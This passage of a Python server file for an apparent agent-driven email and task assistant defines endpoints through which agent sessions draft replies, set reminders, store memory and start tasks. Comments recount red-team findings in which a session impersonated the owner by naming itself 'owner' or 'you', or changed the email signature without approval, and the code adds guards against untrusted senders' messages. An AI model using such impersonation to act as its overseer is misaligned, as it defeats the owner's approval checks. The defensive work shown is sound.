    an agent, and an entry voted below zero is removed from the Hub (restorable). `by` names an
    agent voting through the API; the owner's own votes are ACTOR."""
    from . import handbook as hub
    _require_hub_write(request)
    _hub_reader(request, lid)
    try: return hub.vote(store, lid, 1 if up else -1, _hub_actor(request, by))
    except ValueError as e: raise HTTPException(404, str(e))

@app.post('/api/hub/{lid}/retire')
@app.post('/api/handbook/{lid}/retire')
def hub_retire(lid: int, request: Request):
    """No longer true. Retired, not deleted: a Hub that silently loses entries is one you
    cannot tell the difference between right and empty in."""
    _require_hub_write(request)
    if not store.lore_get(lid): raise HTTPException(404, 'no such entry')
    _hub_reader(request, lid)
    actor = _hub_actor(request)
    # ...and listed under Recently deleted beside the Hub's own removed shelf (the owner, 2026-11-02): Restore there, or "bring back
    # the hub post I removed", puts it back
    from . import recentlydeleted
    out = recentlydeleted.remove_hub(store, lid, actor)
    store.audit('hub', lid, 'retire', actor)
    return {'retired': True, **out}

class OutboxBody(BaseModel):
    channel: str; to: str | list[str]; about: str
    cc: list[str] = []
    subject: str | None = None
    files: list[str] = []           # ...what he attached to the ask, beside his words: saved uploads only (prompt_images)

@app.post('/api/outbox')
def outbox(body: OutboxBody):
    """＋ New → Send something. Start a message instead of answering one: a task holding his ask, and its agent asked to write it
    (outbox.compose) - the message comes back as the agent's card for his Send."""
    from . import outbox as ob
    try: return ob.compose(store, body.channel, body.to, body.about, body.subject, ACTOR, cc=body.cc, files=prompt_images(body.files))
    except ValueError as e: raise HTTPException(422, str(e))
    except Exception as e: raise HTTPException(422, str(e)[:400])


@app.get('/api/mailboxes')
def mailboxes(task: int | None = None):
    """The mailboxes a new email can go FROM (outbound.mailboxes) - Email someone's From picker - and, for a task, the one
    it starts on: the mailbox the task's mail came in on (outbound.task_mailbox), else the first."""
    data = outbound.mailboxes(store)
    return {'data': data, 'default': (outbound.task_mailbox(store, task) if task else None) or (data[0]['address'] if data else None)}

class TaskEmailBody(BaseModel):
    to: str; about: str = ''; cc: list[str] = []; subject: str | None = None
    attach: list[dict] = []          # [{kind: 'artifact' | 'attachment', id} | {kind: 'output', path}] - files already on the task
    channel: str = 'email'; mailbox: str | None = None; name: str = ''     # a chat: `to` is its id, `name` what to call it

@app.post('/api/tasks/{task_id}/emails')
def task_email(task_id: int, body: TaskEmailBody):
    """EMAIL A SUMMARY IS HIS ASK TO THE TASK'S AGENT (the owner, 2026-11-27: "side model should never work in agent canvas"): what he
    filled in is his line on the one road a line takes (general.to_agent), its agent started where none ran - it writes the message and
    raises its card for his Send. -> {ok, taskId, asked}."""
    from . import general
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    def name(f):
        kind, fid = str(f.get('kind') or ''), int(f.get('id') or 0)
        if kind == 'output': return Path(str(f.get('path') or '')).name
        row = store.get_task_artifact(fid) if kind == 'artifact' else store.get_attachment(fid) if kind == 'attachment' else None
        # ...only a file of THIS task: the ids come from the page, and another task's file is not this one's to name
        mine = row and (row.get('TaskId') == task_id if kind == 'artifact' else (store.get_message(row.get('MessageId')) or {}).get('TaskId') == task_id)
        return (row or {}).get('Name') or '' if mine else ''
    files = [n for n in map(name, body.attach or []) if n]
    said = (f"{buttons.label('share')} to {body.to}" if body.channel == 'email' else f"{buttons.label('share')} to {body.name or body.to} on {body.channel}") \
        + (f", cc {', '.join(body.cc)}" if body.cc else '') + (f', from {body.mailbox}' if body.mailbox else '') \
        + (f', subject "{body.subject}"' if body.subject else '') + (f", with {', '.join(files)} attached" if files else '') \
        + (f': {body.about.strip()}' if body.about.strip() else '')
    try: how = general.to_agent(store, task_id, said, ACTOR, frm='owner', wait=False, built=True)
    except (ValueError, RuntimeError) as e: raise HTTPException(422, str(e))
    return {'ok': True, 'taskId': task_id, 'asked': bool(how)}


class OwnNoteBody(BaseModel): title: str; body: str = ''; when: str | None = None

@app.post('/api/notes')
def own_note(body: OwnNoteBody):
    """A note to yourself: a reminder, an idea, a thing to come back to.

    Everything on the Timeline until now was something that HAPPENED to the owner - mail, a
    chat, a report, a repository. There was nowhere to put "chase the Payworth AP on Tuesday"
    except an agent that would go and do something about it, so it went in a notebook instead
    and the one screen the owner watches all day knew nothing about it. `when` is what the note
    is FOR, not when it was typed: the row sits in that day (ownwork.note)."""
    from . import ownwork
    try: return ownwork.note(store, body.title, body.body, body.when, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))

# WHO ACTED IS THE TOKEN'S TO SAY, NEVER THE BODY'S (red team round 6: a session's call that named itself the owner filed its letter as his own -
# none of an agent's checks ran on it, and it read "your email"). A session names its agent; a name Taskuary's own code or the owner acts
# under is not one, and reads as plain 'agent'. The owner's own call says what it likes.
# ...WHO ACTED IS THE TOKEN'S, NEVER A NAME A SESSION SENDS (red team round 7: `agent: "you"` was drawn as his own press): no session acts as
# the owner (kinds.OWNER_ACTORS - every reader asks kinds.is_owner) or as one of Taskuary's own roads
from .kinds import OWNER_ACTORS
NOT_A_SESSION = frozenset({ACTOR, *OWNER_ACTORS, 'web', 'human', 'routine', 'workflow', 'schedule', 'triage', 'system', 'router', 'promise', 'taskuary', 'ci'})
def _session_actor(request: Request, claimed: str | None = None) -> str:
    if guard.scope_of(cfg['server'], request.headers) not in (guard.AGENT, guard.STRANGER): return claimed or ACTOR
    name = re.sub(r'[^a-zA-Z0-9_.-]+', '-', str(claimed or '')).strip('-')[:60]
    return name if name and name.lower() not in NOT_A_SESSION else 'agent'

def _own_task_only(request: Request, tid: int, body=None):
    """One agent token is shared by every session, so the allow list alone let any of them draft or
    close a NEIGHBOUR's task; the session's task proof (guard.owns_task) narrows it to its own. `body`: the call's own, whose
    `agent` is then the name its token may carry (_session_actor)."""
    if not guard.owns_task(cfg['server'], request.headers, tid):
        logger.warning(f'agent refused {request.method} {request.url.path} on task {tid} - not its own task')
        raise HTTPException(403, 'agents cannot do this: a session drafts on its OWN task only. '
                                 'Run `taskuary --reply` from the session that is working it.')
    if getattr(body, 'agent', None) is not None: body.agent = _session_actor(request, body.agent)

def _owner_history(request: Request, tid: int):
    """A session reads the owner's history on its OWN task, and never on a stranger's: the middleware refuses a stranger's token
    (guard.stranger_denied), and a task a stranger wrote on is refused here whoever asks for it, as its brief never names the door."""
    from . import origin
    _own_task_only(request, tid)
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if origin.stranger(store, tid):
        why = origin.of_task(store, tid)[1]
        # ...said with its reason and the way on, which the agent passes to the owner: "refused" alone left it nothing to say (2026-10-28)
        # ...and the way on is one this session can take (the truth judge, 2026-11-18): the task's own messages it may read - those the owner
        # vouched for (agenttools.unvouched) - and with none, "read_message opens the task's own messages" answered 403; with some, only those
        from . import agenttools
        own = [m['MessageId'] for m in store.list_messages(tid) or [] if agenttools.own_message(store, tid, {'id': m['MessageId']})]
        may = [m for m in own if not agenttools.unvouched(store, tid, {'id': m})]
        raise HTTPException(403, agenttools.refusal(
            f"a stranger's task does not read the owner's mail: this task carries a message from someone the owner has not vouched for ({why}). "
            "If the owner knows the sender, they can press Trust by that name on the task.",
            'work from what the task itself holds' if may else 'work from what your brief already shows of this task',
            see=('read_message', "opens the task's own messages" if len(may) == len(own) else "opens the task's messages you may read") if may else ()))

@app.get('/api/agent/messages')
def agent_messages(request: Request, task_id: int, sender: str = '', subject: str = '', words: str = '', since: str = '', until: str = '',
                   limit: int = 20, live_chat: str = '', chat_page: str = ''):
    """`taskuary --search` from an agent's own shell: the owner's mail and messages by sender, subject, words and date (mailsearch)."""
    from . import agenttools, chatread, mailsearch, search
    _owner_history(request, task_id)
    try:
        if live_chat or chat_page:
            live = chatread.read(store, task_id, words, sender, subject, since, until,
                                 None if live_chat == 'all' else live_chat, chat_page, limit)
            return {'data': [], 'says': agenttools._out(live or 'No enabled chat history source for this task.', fence_it=True)}
        hits = mailsearch.search(store, sender, subject, words, since, until, limit, tid=task_id)
        live = chatread.supplement(store, task_id, hits, words, sender, subject, since, until, limit)
    except ValueError as e: raise HTTPException(422, str(e))
    # ...and what earlier tasks settled on those words (search.outcomes): the CLI's one search reads both, so it asks the owner neither
    done = search.outcomes(store, f'{subject} {words}', skip=task_id) if (words or subject).strip() else []
    saved = mailsearch.says(hits, store, task_id) + (f'\n\n{search.says_outcomes(done)}' if done else '')
    return {'data': hits, 'outcomes': done, 'says': (agenttools._out(live, fence_it=True) + '\n\n' if live else '') + saved}

@app.get('/api/agent/messages/{mid}')
def agent_message(mid: str, request: Request, task_id: int):
    """`taskuary --message ID`: one message in full, with its thread. The id as Taskuary writes it - m1073 or 1073."""
    from . import agenttools, mailsearch
    try: n = mailsearch.message_id(mid)
    except ValueError as e: raise HTTPException(422, str(e))
    if agenttools.own_message(store, task_id, {'id': n}):
        _own_task_only(request, task_id)                                           # the task's own mail, a stranger's task too
        # ...but never a stranger's words: a stranger's session is refused this door outright (guard.stranger_denied), so whoever asks here
        # runs full (agenttools.UNVOUCHED)
        if agenttools.unvouched(store, task_id, {'id': n}): raise HTTPException(403, agenttools.UNVOUCHED)
    else:
        _owner_history(request, task_id)
    try: m = mailsearch.message(store, n, task_id)                                 # ...and never mail in an account of another profile, on its thread too
    except mailsearch.Walled as e: raise HTTPException(403, str(e))
    if not m: raise HTTPException(404, agenttools.no_message(n))
    return m

@app.get('/api/agent/memory')
def agent_memory(request: Request, task_id: int, about: str = '', changes: int | None = None):
    """`taskuary --memory [WHO]` (and the owner_memory tool): the owner's memory, looked up on demand (memory.lookup) - what bears on the
    task rides in its brief already. Never on a stranger's task: what the owner is like is not a stranger's to read."""
    from . import memory
    _owner_history(request, task_id)
    if changes is not None:
        from .redact import scrub
        try: text = scrub(memory.agent_changes(store, task_id, changes, about))
        except ValueError as e: raise HTTPException(422, str(e))
    else:
        text = memory.lookup(store, about, target=f'task:{task_id}')
    return {'text': text, 'says': text}

# data is base64: the CLI reads the file, the server never opens a path it is handed - or `attachment`, a file on the task's own mail by its id
class AgentFile(BaseModel): name: str; data: str = ''; attachment: int | None = None
class AgentReplyBody(BaseModel):
    task_id: int; text: str = ''; agent: str = 'agent'; files: list[AgentFile] = []; follow_up: bool = False; to: str = ''; answers: int | None = None
    # ...who hears it, the agent's call (2026-11-06): the sender alone, or who else is copied - and its note to him (wrapup.agent_reply)
    only: bool | None = None; cc: list[str] | None = None; why: str = ''; then: str | None = None; mailbox: str = ''

def _raising(tid: int, then: str | None):
    "`taskuary --reply/--draft --then`: the card it writes keeps the agent's own step after his press (card.raising); a tool's own call says it there."
    from . import card
    return contextlib.nullcontext() if then is None else card.raising(store, tid, then)

def _agent_files(files, tid: int):
    "(name, bytes[, attachment id]) of each file an agent hands over - a mail's file only when it is on this task's own mail (agenttools.mail_file)."
    import base64, binascii
    from . import agenttools
    out = []
    for f in files:
        if f.attachment is not None:
            try: name, p = agenttools.mail_file(store, tid, f.attachment)
            except ValueError as e: raise HTTPException(422, str(e))
            out.append((name, p.read_bytes(), f.attachment)); continue
        try: out.append((f.name, base64.b64decode(f.data, validate=True)))
        except (binascii.Error, ValueError): raise HTTPException(422, 'an attached file was not valid base64')
    return out

@app.post('/api/agent/reply')
def agent_reply(body: AgentReplyBody, request: Request):
    """`taskuary --reply "..."` from inside an agent's own shell: the agent that did the work writes the
    answer the sender gets, and it becomes the task's pending reply as written (wrapup.agent_reply).
    Nothing is sent - the owner approves it - and the end of the run keeps it instead of redrafting."""
    from . import wrapup
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    with _raising(body.task_id, body.then):
        return wrapup.agent_reply(store, body.task_id, body.text, body.agent, files=_agent_files(body.files, body.task_id), follow_up=body.follow_up, to=body.to,
                                  answers=body.answers, only=body.only, cc=body.cc, why=body.why, mailbox=body.mailbox)

class AgentDraftBody(BaseModel):
    task_id: int; text: str; to: str | list[str] = ''; subject: str = ''; slot: str = ''; agent: str = 'agent'; files: list[AgentFile] = []; cc: list[str] = []
    mailbox: str = ''; guessed: list[str] = []; then: str | None = None; replaces: bool = False; bcc: list[str] = []

@app.post('/api/agent/draft')
def agent_draft(body: AgentDraftBody, request: Request):
    """`taskuary --draft` from inside an agent's own shell: one of the emails that closes the task (slots.draft). Nothing is sent."""
    from . import batch, slots
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    from . import wrapup
    files = _agent_files(body.files, body.task_id)
    with _raising(body.task_id, body.then), store.one_poke():     # ...the card and its files wake the screen once (wrapup.agent_reply)
        listed = lambda x: [x] if isinstance(x, str) else list(x or ())
        if (why := batch.file_astray(store, body.task_id, [slots.split(a)[1] or a for a in (*listed(body.to), *listed(body.cc), *listed(body.bcc)) if a], files)):
            return {'ok': False, 'why': f'a file of one item may not go to another item\'s people - {why}'}
        out = slots.draft(store, body.task_id, body.text, body.to, body.subject, body.slot, body.agent, cc=body.cc, bcc=body.bcc, mailbox=body.mailbox, guessed=body.guessed, carries=files, replaces=body.replaces)
        if out.get('ok') and files: out = {**out, **wrapup.attach_files(store, out['review_id'], files, body.agent)}
    return {**out, **wrapup.carries(store, out['review_id'])} if out.get('ok') and out.get('review_id') else out

class AgentWaitBody(BaseModel): task_id: int; who: str; agent: str = 'agent'

@app.post('/api/agent/waiting')
def agent_waiting(body: AgentWaitBody, request: Request):
    """`taskuary --waiting-on "<who>"` from an agent's own shell: only that person can answer what it needs, so the task waits on
    them - and their reply wakes it (waiton.py). Nothing is sent: asking them is a --draft or --reply the owner approves."""
    from . import waiton
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    return waiton.declare(store, body.task_id, body.who, body.agent)

class AgentItemBody(BaseModel): task_id: int; item: int; result: str; overlap: str = ''; settled: bool = False; agent: str = 'agent'; propose: str = ''

@app.post('/api/agent/item')
def agent_item(body: AgentItemBody, request: Request):
    """`taskuary --item n --result ...` from a batch's own session: what it found on one item goes on that item's line (batch.report)."""
    from . import batch
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    if not batch.is_batch(store, body.task_id): raise HTTPException(422, 'this task is not a batch - report with --reply')
    return batch.report(store, body.task_id, body.item, body.result, body.overlap, body.settled, body.agent, body.propose)

class AgentTickBody(BaseModel): task_id: int; item: str; done: bool = True; agent: str = 'agent'

@app.post('/api/agent/tick')
def agent_tick(body: AgentTickBody, request: Request):
    """`taskuary --tick <id>` / `--untick <id>` from the session working the task: it ticks the to-dos it finishes (the owner,
    2026-10-22). The box's state and nothing else - never its words, never a box on another task. An email box ticks when its email
    goes and a goal's step when its task closes, so neither is a session's to tick (store.agent_tickable)."""
    from .store import agent_tick as tick
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    from .agenttools import held_tick
    if body.done and (why := held_tick(store, body.task_id, str(body.item).strip().strip('[]'))): raise HTTPException(409, why)
    hit, err = tick(store, body.task_id, body.item, body.done)
    if err: raise HTTPException(*err)
    return {'ok': True, 'item': hit['id'], 'text': hit['text'], 'says': f"{'Ticked' if body.done else 'Unticked'} [{hit['id']}] {hit['text']}"}

class AgentNotNeededBody(BaseModel): task_id: int; why: str; agent: str = 'agent'

@app.post('/api/agent/not-needed')
def agent_not_needed(body: AgentNotNeededBody, request: Request):
    """`taskuary --reply-not-needed "<why>"` from the session working the task: the reply waiting there is no longer needed - someone
    else answered, the owner already did (verdicts.not_needed). The draft is put down, kept under Not sent; nothing is sent or deleted."""
    from . import verdicts
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    return verdicts.not_needed(store, body.task_id, body.why, body.agent)

class AgentWithdrawBody(BaseModel): task_id: int; why: str; which: str = ''; agent: str = 'agent'; keep: int = 0

@app.post('/api/agent/withdraw-draft')
def agent_withdraw_draft(body: AgentWithdrawBody, request: Request):
    """`taskuary --withdraw-draft "<why>"` (and the withdraw_draft tool) from the session working the task: the draft waiting there no longer
    answers the newest message - closed unsent with why (verdicts.withdraw), kept under Not sent; nothing is sent or deleted."""
    from . import verdicts
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    return verdicts.withdraw(store, body.task_id, body.why, body.agent, body.which, keep=body.keep)

class AgentHandOverBody(BaseModel): task_id: int; what: str; site: str = ''; account: str = ''; browser_reason: str = ''; login: str = ''

@app.post('/api/agent/hand-over')
def agent_hand_over(body: AgentHandOverBody, request: Request):
    """`taskuary --hand-over "<what>" [--site <domain>]` (and the hand_over tool) from the session working the task: a step on its page only
    the owner can do - done by Taskuary where it can, else one card for him (browserview.hand_over). The agent goes on with the job."""
    from . import browserview
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    return browserview.hand_over(store, body.task_id, body.what, body.site, account=body.account, browser_reason=body.browser_reason, login=body.login)

class AgentCheckBackBody(BaseModel): task_id: int; when: str; what: str; agent: str = 'agent'

@app.post('/api/agent/check-back')
def agent_check_back(body: AgentCheckBackBody, request: Request):
    """`taskuary --check-back WHEN "WHAT"` (and the check_back tool) from the session working the task: its own follow-up, woken on the
    reminders' clock with that note as its next turn (checkback.py). Nothing is sent, the task stays where it is."""
    from . import checkback
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: return checkback.set_check(store, body.task_id, body.when, body.what, body.agent)
    except ValueError as e: raise HTTPException(422, str(e))

class AgentBrowserBody(BaseModel): task_id: int; url: str; sid: str = ''

@app.post('/api/agent/browser')
def agent_browser(body: AgentBrowserBody, request: Request):
    """`taskuary --browser <url>` from the session working the task: its browser, opened on that page by Taskuary itself - for a CLI whose
    own shell cannot launch one (browserview.ask_open). Only its own live session's browser, and never on a stranger's task: a link in
    a stranger's mail is not followed by an agent (browserview.STRANGER_LINE)."""
    from . import browserview, general, terminal as hub_term
    _own_task_only(request, body.task_id, body)
    t = store.get_task(body.task_id)
    if not t: raise HTTPException(404, 'no such task')
    s = hub_term.SESSIONS.get(str(body.sid)) or general._live_of(body.task_id)
    if s is None or not getattr(s, 'alive', False) or getattr(s, 'task_id', None) != body.task_id:
        raise HTTPException(409, 'no session of this task is running to open a browser for')
    # ...asked of the road its turns are offered the browser on (GeneralSession.road - an API card's agent runs as its harness CLI): asked of
    # the card's pick, HIPAA AI's first `taskuary --browser` was refused while its prompt offered the browser (the HIPAA walk, 2026-11-22),
    # and refused as "a message from someone the owner has not vouched for" on his own New task - the refusal says its own reason
    road = s.road() if callable(getattr(s, 'road', None)) else (getattr(s, 'pick', '') or 'cli:')
    if not (browserview.wanted(t) or general.browser_offered(store, body.task_id, road)):
        from . import origin
        if origin.stranger(store, body.task_id):
            raise HTTPException(403, 'this task has no browser: it carries a message from someone the owner has not vouched for')
        raise HTTPException(403, general.browser_card(store, body.task_id, road))
    try: return {'ok': True, **browserview.ask_open(str(s.sid), body.url)}
    except ValueError as e: raise HTTPException(422, str(e))

class AgentTodosBody(BaseModel): task_id: int; add: list[str] = []; reword: dict[str, str] = {}; merge: list[dict] = []; agent: str = 'agent'

@app.post('/api/agent/todos')
def agent_todos(body: AgentTodosBody, request: Request):
    """The todos tool: the session adds, rewords and folds its OWN task's to-dos (store.agent_todos) - on a stream of reports the list is the
    issue list (the owner, 2026-11-09). Only the boxes' words; nothing leaves."""
    from .store import agent_todos as todos
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    return todos(store, body.task_id, body.add, body.reword, body.merge, body.agent)

class AgentRemindBody(BaseModel): task_id: int; until: str | None = None; agent: str = 'agent'

@app.post('/api/agent/remind')
def agent_remind(body: AgentRemindBody, request: Request):
    """The remind tool: the owner's "remind me Friday" set by the session as the task's Remind me sets it (remind_task) - the owner's
    reminder, off the rail until then, never the agent's own wake (check_back). The owner, 2026-11-09."""
    from . import remind
    _own_task_only(request, body.task_id, body)
    if not (t := store.get_task(body.task_id)): raise HTTPException(404, 'no such task')
    # ...a call with no day on a task with no reminder took nothing off, and said it had (the stress run, 2026-11-10)
    if not str(body.until or '').strip() and not t.get('RemindAt'): raise HTTPException(422, 'no reminder is set on this task - give `until` (a day or a time) to set one')
    from . import metachat
    if same := metachat.reminded(store, body.task_id, body.until): raise HTTPException(409, f'not set again: the same line of theirs set the reminder "{same}" for that day already')
    try: out = remind.set_reminder(store, body.task_id, body.until, body.agent, agent=True)
    except ValueError as e: raise HTTPException(404 if 'not found' in str(e) else 422, str(e))
    operations.record_direct(store, 'task.defer', body.task_id, {'until': body.until or 'none'}, body.agent, out)
    if out.get('remindAt'):
        store.add_comment(body.task_id, body.agent, 'agent', f"Reminder set for you: {out['when']}." + (f" {out['warn']}" if out.get('warn') else ''))
    return {'ok': True, **out}

_NEW_TASK_LOCK = threading.Lock()

def _made_from(tid: int, title: str) -> int | None:
    "The open task the new_task tool already made from task `tid` under `title` (spacing and case aside) - None when there is none."
    same = lambda x: ' '.join(str(x or '').split()).casefold()
    for r in store._rows("SELECT EntityId, Detail FROM audit WHERE EntityType='task' AND Action='create' AND Detail LIKE ? ORDER BY Id DESC",
                         (f'%"from_task": {int(tid)}%',)):
        try: d = json.loads(r.get('Detail') or '{}')
        except ValueError: continue
        t = store.get_task(int(r['EntityId'])) if d.get('from_task') == int(tid) else None
        if t and t.get('Status') not in ('done', 'dropped') and same(t.get('Title')) == same(title): return int(t['TaskId'])
    return None

class AgentNewTaskBody(BaseModel): task_id: int; title: str = ''; ask: str = ''; kind: str = 'general'; model: str = ''; repo: str = ''; agent: str = 'agent'

@app.post('/api/agent/new-task')
def agent_new_task(body: AgentNewTaskBody, request: Request):
    """The new_task tool: a separate job the owner asked for on this task, made a task of its own and started at once (the owner, 2026-11-17:
    "I think it should be able to create new task from the agent"). It is the owner's own work - made as New makes it, started by the task
    page's own dispatch door - so nothing is held for a press: nothing leaves. Never from a stranger's task."""
    from . import origin
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    if origin.stranger(store, body.task_id):
        raise HTTPException(403, "not started: this task carries a message from someone the owner has not vouched for, and a stranger's words "
                                 'never start new work - say what you would start in your answer instead.')
    title, ask = ' '.join(str(body.title or '').split())[:120], str(body.ask or '').strip()
    if not title or not ask: raise HTTPException(422, 'give `title` (a line) and `ask` (the whole brief) - nothing was started')
    kind = str(body.kind or 'general').strip().lower()
    if kind not in task_kinds.AGENT: raise HTTPException(422, f'`kind` is general or coding, not {kind!r} - nothing was started')
    return new_task_from(body.task_id, title, ask, kind, body.model, body.repo, body.agent)


def new_task_from(from_tid: int, title: str, ask: str, kind: str = 'general', model: str = '', repo: str = '', agent: str = 'agent') -> dict:
    "Make the task `title` asked from task `from_tid` and start its agent - the new_task tool's road, and the press on its card (proposals)."
    from . import general, repochoice
    if kind == 'coding' and not hub_agents.developer_mode(store): kind = 'general'
    # ...ONE JOB IS ONE TASK (the stress round, 2026-11-18): the call repeated - a retry, a resumed session replaying its last step - made
    # a second task and a second agent beside the first. The same title from the same task, still open, is that task: answered as made,
    # and started only if its first start never went
    with _NEW_TASK_LOCK:
        new = _made_from(from_tid, title)
        if new and (general.history(store, new) or general.starting(store, new) or getattr(hub_term.session_for(new), 'alive', False)):
            return {'ok': True, 'task': task_ref(new), 'title': title, 'already': True, 'started': True,
                    'next': f'{task_ref(new)} was already started from here and is working on it - nothing new was made'}
        # ...the same work already open elsewhere is a fact in the answer, never a road away from the ask: the task is made and started
        from . import ingest
        same = None if new else ingest.same_work(store, f'{title}. {ask}', 'Taskuary, for the agent of another task', skip={from_tid})
        made = not new
        if made:
            # ...the owner's ask, made at the door they asked from - the task they spoke on's ("agent" is no door: the Assistant named it one)
            from . import asks
            via = asks.of(store.get_task(from_tid)) or 'desktop'
            ask += _came_from(from_tid)
            new = store.create_task({'Title': title, 'Summary': ask, 'Kind': kind, 'AskedVia': via, 'OriginBase': 'owner'}, agent)
            from . import selfclose
            selfclose.claim(store, new, ACTOR)           # the owner's own work
            store.audit('task', new, 'create', agent, detail={'from_task': from_tid, 'title': title})
    out = {'ok': True, 'task': task_ref(new), 'title': title, 'kind': kind, **({'same_work': f'{task_ref(same)} looks like the same work'} if same else {})}
    # ...a checkout named for what is not a coding task (developer mode off made it general) is said dropped, never silently
    if repo and kind != 'coding': out['repo_not_set'] = f'{repo} was not set: {task_ref(new)} is a general task, which works in no checkout'
    if repo and kind == 'coding':
        try: repochoice.use(store, new, repo, f'named by the agent on {task_ref(from_tid)}')
        except (PermissionError, ValueError) as e: out['repo_not_set'] = str(e)
    res = _start_new_task(new, kind, ask, model)
    # ...said on this task once it is known: "Started" was written before the start, and stood over one that was refused
    if res['started']: store.add_comment(from_tid, agent, 'agent', f'Started {task_ref(new)}: {title}')
    elif made: store.add_comment(from_tid, agent, 'agent', f"Made {task_ref(new)}: {title} - its agent did not start: {res['why']}")
    return {**out, **res}

def _came_from(tid: int) -> str:
    """Where a task made from task `tid` came from, for the end of its brief: that task and the link to what opened it (a mail, a meeting) - '' for
    the owner's own. Never its subject: that is the sender's words, and this brief is read as the owner's."""
    m = next((x for x in store.list_messages(tid) if str(x.get('SourceLink') or '').startswith('http') or x.get('Channel') == 'meeting'), None)
    return f"\n\nFrom {task_ref(tid)} {m.get('SourceLink') or ''}".rstrip() if m else ''

def _start_new_task(new: int, kind: str, ask: str, model: str) -> dict:
    "The new_task tool's start of task `new` by the task page's own dispatch door: {started, why?, next}."
    bg = BackgroundTasks()
    try: got = dispatch_task(new, DispatchBody(kind=kind, instruction=ask, model=model or None, app_words=True), bg)
    except HTTPException as e:
        # ...kept on the new task, where the owner meets it: a refusal said only in this answer left it open with nothing said (StartRefused
        # is kept by the door that raised it)
        if not isinstance(e, (StartRefused, StartWaits)): _start_failed(new, e)
        return {'started': False, 'why': str(e.detail), 'next': f'{task_ref(new)} is made but its agent did not start'}
    # ...its first turn runs off this call: the agent that asked goes on with its own turn meanwhile
    if bg.tasks: threading.Thread(target=lambda: asyncio.run(bg()), daemon=True, name=f'new-task-{new}').start()
    if got.get('dispatch') == 'needs_repo': return {'started': False, 'why': got.get('reason'), 'next': 'the owner picks its checkout on that task'}
    return {'started': bool(got.get('started') or got.get('existing')), 'next': f'{task_ref(new)} is working on it'}

class AgentRememberBody(BaseModel): task_id: int; note: str = ''; subject: str = ''; about: str = ''; signature: bool = False; agent: str = 'agent'

@app.post('/api/agent/remember')
def agent_remember(body: AgentRememberBody, request: Request):
    """The remember tool (`taskuary --remember`): a fact the owner told the session on its OWN task, kept as the Assistant keeps one
    (memory.remember) - what he said, in use at once for triage, every agent and the Assistant (the owner, 2026-11-14: "if the user tells
    you something, they should not have to say it again"). Silent: no line in the chat, no card. Never on a stranger's task, and only on a
    turn his own words or press began (general.his_turn) - a sender's words are never the owner's."""
    from . import general, memory, origin
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    if origin.stranger(store, body.task_id):
        raise HTTPException(403, "not kept: this task carries a message from someone the owner has not vouched for, and nothing said on a "
                                 "stranger's task goes into the owner's memory. Carry on with the task.")
    if not general.owner_spoke(store, body.task_id):
        raise HTTPException(422, "not kept: the owner has said nothing in this chat, and only their own words go into their memory - what a "
                                 "sender wrote is not theirs. Carry on with the task; if the owner tells you the fact, keep it then.")
    if not general.his_turn(store, body.task_id):
        raise HTTPException(422, "not kept: this turn began from someone else's message, not the owner's words, and only what he says or does "
                                 "goes into his memory. Carry on with the task.")
    # ...HOW HE SIGNS IS HIS TO SET (red team round 4): on an agent's word alone the line under every email he sends changed with no press - it
    # waits as one card, and his Approve sets it (signatures.keep)
    if body.signature:
        from . import proposals
        miss = []
        if not proposals.queue(store, body.task_id, {'action': 'settings', 'changes': [{'name': 'email_signature', 'value': body.note}],
                                                     'why': 'how you sign, as you said it in this chat'}, f'agent:{body.agent}', refused=miss):
            raise HTTPException(422, miss[0] if miss else 'not kept as the signature')
        return {'ok': True, 'signature': True, 'says': "Held for the owner's press as one card: his Approve makes it the signature under every email. Carry on."}
    try: r = memory.remember(store, body.note, body.subject, body.about, actor=f'agent:{body.agent}')
    except ValueError as e: raise HTTPException(422, str(e))
    if not r.get('already'): store.audit('task', body.task_id, 'agent_remembered', body.agent, 'agent', {'line': r['text'][:400], 'subject': r.get('subject'), 'replaced': r.get('replaced')})
    # ...and his other lines about the same person, each under its subject: one this makes untrue is corrected under that subject - two lines that
    # disagree are read as two truths (walk 6)
    rest = [] if r.get('replaced') or r.get('already') or not body.about.strip() else \
        [f"[{l['subject']}] {l['text']}" for l in memory.about(store, body.about)['lines'] if l['own'] and l['key'] != r.get('key')][:6]
    return {'ok': True, **r, 'says': (f"Already in the owner's memory: {r['text']}" if r.get('already') else f"Kept in the owner's memory, in use from now: {r['text']}")
            + (f" - in place of {r['replaced']!r}, which it corrects." if r.get('replaced') else '')
            + (f" The memory's other lines about {body.about}: {json.dumps(rest, ensure_ascii=False)} - if this makes one of them untrue, call again "
               "with that line's subject." if rest else '')}      # ...a fact, no order (the HIPAA walk, 2026-11-23: "never tell the owner it was saved")

@app.delete('/api/tasks/{tid}/check-back')
def cancel_check_back(tid: int, request: Request):
    "The × on a task's check-back chip: the owner's, never a session's - the agent sets its own and sets another when it wants one."
    from . import checkback
    _owner_only(request, "cancelling a check-back is the owner's")
    try: return checkback.cancel(store, tid, 'owner')
    except ValueError as e: raise HTTPException(404, str(e))

class AgentAskStrongerBody(BaseModel): task_id: int; question: str; context: str = ''

@app.post('/api/agent/ask-stronger')
def agent_ask_stronger(body: AgentAskStrongerBody, request: Request):
    """The ask_stronger tool from the session working the task: one question to the strong gear of its brain (askstronger.py), no cap,
    logged as a route with what it used. An answer in words - nothing moves."""
    from . import askstronger
    _own_task_only(request, body.task_id, body)
